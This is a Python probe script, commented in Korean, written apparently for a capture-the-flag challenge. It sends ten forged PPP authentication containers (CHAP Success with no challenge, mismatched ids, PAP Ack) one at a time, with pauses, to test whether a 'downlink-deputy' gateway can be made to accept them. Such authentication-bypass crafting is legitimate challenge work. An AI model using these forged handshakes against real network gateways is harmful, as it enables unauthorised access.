#!/usr/bin/env python3
"""downlink-deputy 오라클 탐침 — 후보 소량을 순차, 4초 간격으로만 전송한다.
성공(rejected 가 아닌 응답) 또는 연결 오류 시 즉시 중단. 대량 시도 금지."""
import socket, struct, sys, time, json

HOST, PORT = "ctf.schlisa.org", 32528
GAP = 4.0

def pco(*containers):
    body = b"\x80" + b"".join(containers)
    return bytes([0x27, len(body)]) + body

def cont(cid, ppp):
    return struct.pack(">H", cid) + bytes([len(ppp)]) + ppp

def ppp(code, ident, data=b""):
    return bytes([code, ident]) + struct.pack(">H", 4 + len(data)) + data

LCP_CHAP = cont(0xC021, ppp(1, 0x41, bytes.fromhex("0305c22305")))
LCP_NOAUTH = cont(0xC021, ppp(1, 0x41))
LCP_PAP = cont(0xC021, ppp(1, 0x41, bytes.fromhex("0304c023")))
CH = cont(0xC223, ppp(1, 0x17, b"\x04" + bytes.fromhex("a1b2c3d4") + b"GW"))
OK = cont(0xC223, ppp(3, 0x17))
OK_BAD_ID = cont(0xC223, ppp(3, 0x00))
FAIL = cont(0xC223, ppp(4, 0x17))
IPCP = cont(0x8021, ppp(1, 0x31, bytes.fromhex("03060a2d0002")))
PAP_ACK = cont(0xC023, ppp(2, 0x01, b"\x00"))

# 정상 캡처 3개와 일치하는지 자체 점검
assert pco(LCP_CHAP, CH).hex().startswith("271b80c02109014100090305c22305c2230b0117000b04a1b2c3d44757")
assert pco(OK).hex() == "270880c2230403170004"
assert pco(IPCP).hex() == "270e8080210a0131000a03060a2d0002"

CANDS = [
    ("A 전체 순서 LCP+CH+OK+IPCP", pco(LCP_CHAP, CH, OK, IPCP)),
    ("B OK 단독(챌린지 없이 Success)", pco(OK)),
    ("C LCP+OK(챌린지 생략)", pco(LCP_CHAP, OK)),
    ("D LCP+OK+IPCP", pco(LCP_CHAP, OK, IPCP)),
    ("E OK+IPCP", pco(OK, IPCP)),
    ("F IPCP 단독", pco(IPCP)),
    ("G 인증옵션 없는 LCP+OK", pco(LCP_NOAUTH, OK)),
    ("H LCP+CH+OK(id 불일치)", pco(LCP_CHAP, CH, OK_BAD_ID)),
    ("I LCP+CH+Failure", pco(LCP_CHAP, CH, FAIL)),
    ("J PAP: LCP(PAP)+PAP Ack", pco(LCP_PAP, PAP_ACK)),
]

def ask(hexstr):
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.settimeout(8)
    s.sendall((hexstr + "\n").encode())
    data = b""
    try:
        while True:
            c = s.recv(4096)
            if not c: break
            data += c
    except socket.timeout:
        pass
    s.close()
    return data.decode(errors="replace").strip()

if __name__ == "__main__":
    only = sys.argv[1:] 
    log = []
    for name, ie in CANDS:
        if only and name[0] not in only:
            continue
        h = ie.hex()
        try:
            r = ask(h)
        except Exception as e:
            print("연결 오류, 중단:", e); break
        print(f"{name:32s} {h[:60]}{'...' if len(h)>60 else ''} -> {r!r}")
        log.append((name, h, r))
        if r != "rejected":
            print(">>> rejected 가 아님 — 중단"); break
        time.sleep(GAP)
    json.dump(log, open("probe.log.json", "w"), indent=1)
